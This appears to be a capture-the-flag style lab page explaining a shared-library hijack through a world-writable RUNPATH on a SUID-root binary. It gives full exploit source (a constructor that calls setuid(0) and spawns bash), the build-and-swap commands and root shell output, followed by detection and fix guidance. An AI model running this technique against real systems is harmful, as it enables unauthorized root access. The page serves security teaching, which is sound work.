# C01 · Station E — Shared-Object Hijack via a Writable RUNPATH · ★★★☆

> **Chapter:** [[Chapter-01-Overview]] · **Next:** [[Chapter-02-Overview]]
> **Host:** `hollow-fileproc-01` (`target-suid`) · **Target:** `/usr/local/bin/report` (SUID root)
> **The bug:** a SUID-root tool loads `libgreet.so` from a world-writable dir on its RUNPATH → swap the `.so` and your code runs as root before `main`.

`report` has a library search path in its ELF header pointing at a world-writable folder; drop your `.so` there and the loader runs it, as root, before `main()`. The native-library cousin of [[C01-Station-C-PATH-Hijack]].

---

## 1. Exploit — do this first

```bash
labuser1@target-suid:~$ cat > /tmp/evil.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
/* runs the instant the library is loaded, before main gets going */
__attribute__((constructor))
void pwn(void) {
    setuid(0); setgid(0);
    system("/bin/bash");
}
void greet(void) {}   /* stub: keep the symbol so 'report' still links/loads */
EOF
labuser1@target-suid:~$ rm -f /opt/lab/lib/libgreet.so
labuser1@target-suid:~$ gcc -shared -fPIC -o /opt/lab/lib/libgreet.so /tmp/evil.c
labuser1@target-suid:~$ /usr/local/bin/report
root@target-suid:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
root@target-suid:/home/labuser1# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

| Token | What it does |
|---|---|
| `__attribute__((constructor))` | run `pwn()` when the `.so` is mapped — **before** `report`'s `main()` |
| `setuid(0); setgid(0)` | the loader gave only EUID `0`; promote real + saved UID/GID so bash keeps root |
| `void greet(void) {}` | `report` calls `greet()`; without the symbol the loader refuses to map the `.so` |
| `rm -f …/libgreet.so` | the dir is `0777` and non-sticky, so you can delete root's file |
| `gcc -shared -fPIC -o /opt/lab/lib/libgreet.so` | build your `.so` into the RUNPATH dir under the exact `DT_NEEDED` name |

---

## 2. How you find it

```bash
labuser1@target-suid:~$ ldd /usr/local/bin/report
	libgreet.so => /opt/lab/lib/libgreet.so (0x00007f...)     # ← non-standard
labuser1@target-suid:~$ objdump -x /usr/local/bin/report | grep -iE 'rpath|runpath'
  RUNPATH              /opt/lab/lib
labuser1@target-suid:~$ ls -ld /opt/lab/lib
drwxrwxrwx 2 root root 4096 ... /opt/lab/lib         # ← 0777, world-writable
```

`ldd` shows a non-standard `libgreet.so`; `objdump -x` (or `readelf -d`) reveals the path is baked in as **RUNPATH** — on Ubuntu 24.04 the linker emits `DT_RUNPATH`, not `DT_RPATH`, by default. `ls -ld` shows the dir is `0777`, so you can write there.

---

## 3. Why it works

The library search path is baked into the binary, so the loader honors it even for SUID programs — `DT_RUNPATH` lives in the *binary*, not the environment. For `report`'s direct dependency `libgreet.so`, the loader searches RUNPATH before the system cache (`LD_LIBRARY_PATH`, which would come first, is stripped under `AT_SECURE`). A `.so` runs code the instant it loads via a `constructor`, which fires while EUID is still `0`.

Deletion is a *directory* operation: you can't overwrite a root-owned file, but `rm` only needs write on the parent dir (`0777`, non-sticky) — so naive `LD_PRELOAD` fails here, yet the file swap wins.

---

## 4. Pitfalls

- **`LD_PRELOAD` / `LD_LIBRARY_PATH`** → ignored under `AT_SECURE=1`. The environment attack is dead on SUID; the writable RUNPATH is what works.
- **Bash drops privileges** unless the constructor runs `setuid(0); setgid(0)` first (or `system("/bin/bash -p")`).
- **Missing exported symbol** — omit `greet()` and the loader aborts with `undefined symbol: greet`. Stub every symbol the original exports.
- **Wrong filename or flags** — the name must match `DT_NEEDED` exactly (`libgreet.so`, not `libgreet.so.1`); the build needs both `-shared` and `-fPIC`.
- **Sticky bit kills it** — if `/opt/lab/lib` were `drwxrwxrwt`, you couldn't `rm` a file you don't own.

---

## 5. Detect & fix

- **Detect:** for every SUID binary, check its `RPATH`/`RUNPATH` dirs for write access, and sweep for world-writable dirs (`find / -type d -perm -0002 2>/dev/null`). Runtime: `auditd -w /opt/lab/lib -p wa`. Full loops in [[Blue-Team-Playbook]].
- **Fix:** lock the dir and file (`chown root:root /opt/lab/lib; chmod 0755 /opt/lab/lib; chmod 0644 /opt/lab/lib/libgreet.so`). Better: don't bake a custom RUNPATH at all — install to `/usr/local/lib`, run `ldconfig`, and keep any plugin dir root-owned.

---

## 6. What you learned

- Any path baked into a privileged binary is a trust boundary — `$PATH` ([[C01-Station-C-PATH-Hijack]]), `argv[1]` ([[C01-Station-D-Command-Injection]]), and `DT_RUNPATH` (here) are the same pattern.
- `AT_SECURE` strips the *environment*, not the *binary* — `LD_PRELOAD` can't rescue you, but a writable RUNPATH still can.
- Deletion needs the parent directory, not the file — the same primitive powers [[C02-Station-C-Writable-Drop-Dir]] and [[C03-Station-B-Writable-Sudo-Script]].

> Next: [[Chapter-02-Overview]] · Related: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
